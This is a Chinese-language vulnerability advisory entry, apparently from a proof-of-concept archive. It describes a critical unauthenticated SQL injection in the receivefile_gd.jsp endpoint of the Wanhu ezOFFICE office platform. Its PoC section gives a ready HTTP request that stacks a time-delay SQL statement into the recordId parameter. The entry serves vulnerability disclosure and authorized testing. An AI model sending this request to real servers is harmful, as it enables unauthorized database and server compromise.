---
title: 万户ezOFFICE协同管理平台 /defaultroot/modules/govoffice/gov_documentmanager/receivefile_gd.jsp;.js SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入,盲注
vendor: 万户
product: 万户ezOFFICE
published: '2025-11-21'
poc: Public
language: http
source: https://gobysec.net/updates#Wanhua
biupoc_url: https://poc.biu.life/ti/r0dOHfVhTysUsMnAW1TgmALckKJMJBFVTDeXlxB7mejCYuUhOIQ-6KEDDzXFWef02Kf2j3jVD4Hr-pfmnHIOIoDqxAomVchogaozhW5S8unZ7SwbKUpQeFASow51k8YJvQZobKp9a78ygLkPM6oUa7Q2h7YcxJ3-WmVFiipmR88q296j3Ij8ND7PrhCTOAvRJAo
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0receivefile_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3129689.html
- https://www.wlaqsys.com/archives/category/web1/%E4%B8%87%E6%88%B7-ezoffice
- https://www.secevery.com/toBugInfo?id=1826525635179356162
- https://idocdown.com/app/articles/blogs/detail/11408
- https://github.com/oLy0/Vulnerability/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0receivefile_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/7049
---

# 万户ezOFFICE协同管理平台 /defaultroot/modules/govoffice/gov_documentmanager/receivefile_gd.jsp;.js SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/r0dOHfVhTysUsMnAW1TgmALckKJMJBFVTDeXlxB7mejCYuUhOIQ-6KEDDzXFWef02Kf2j3jVD4Hr-pfmnHIOIoDqxAomVchogaozhW5S8unZ7SwbKUpQeFASow51k8YJvQZobKp9a78ygLkPM6oUa7Q2h7YcxJ3-WmVFiipmR88q296j3Ij8ND7PrhCTOAvRJAo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入,盲注
- **影响产品**：万户ezOFFICE
- **收录日期**：2025-11-21
- **PoC 状态**：Public

## 描述

万户OA ezofice是万户网络协同办公产品多年来一直将主要精力致力于中高端市场的一款OA协同办公软件产品，统一的基础管理平台,实现用户数据统一管理、权限统一分配、身份统一认证。 万户 ezOFFICE receivefile_gd.jsp 接口处存在SQL注入漏洞，未经身份验证的远程攻击者可利用此漏洞获取数据库权限，深入利用可获取服务器权限。

## PoC

```http
GET /defaultroot/modules/govoffice/gov_documentmanager/receivefile_gd.jsp;.js?recordId=1;WAITFOR+DELAY+'0:0:0'-- HTTP/1.1
```

独立文件：[`pocs/2025/2025_万户ezoffice协同管理平台-defaultroot-modules-govoffice-gov-documentmanager-receivefile-gd-jsp-js-s.http`](../../pocs/2025/2025_万户ezoffice协同管理平台-defaultroot-modules-govoffice-gov-documentmanager-receivefile-gd-jsp-js-s.http)


## 参考链接

- 来源：https://gobysec.net/updates#Wanhua
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0receivefile_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3129689.html
- https://www.wlaqsys.com/archives/category/web1/%E4%B8%87%E6%88%B7-ezoffice
- https://www.secevery.com/toBugInfo?id=1826525635179356162
- https://idocdown.com/app/articles/blogs/detail/11408
- https://github.com/oLy0/Vulnerability/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0receivefile_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/7049
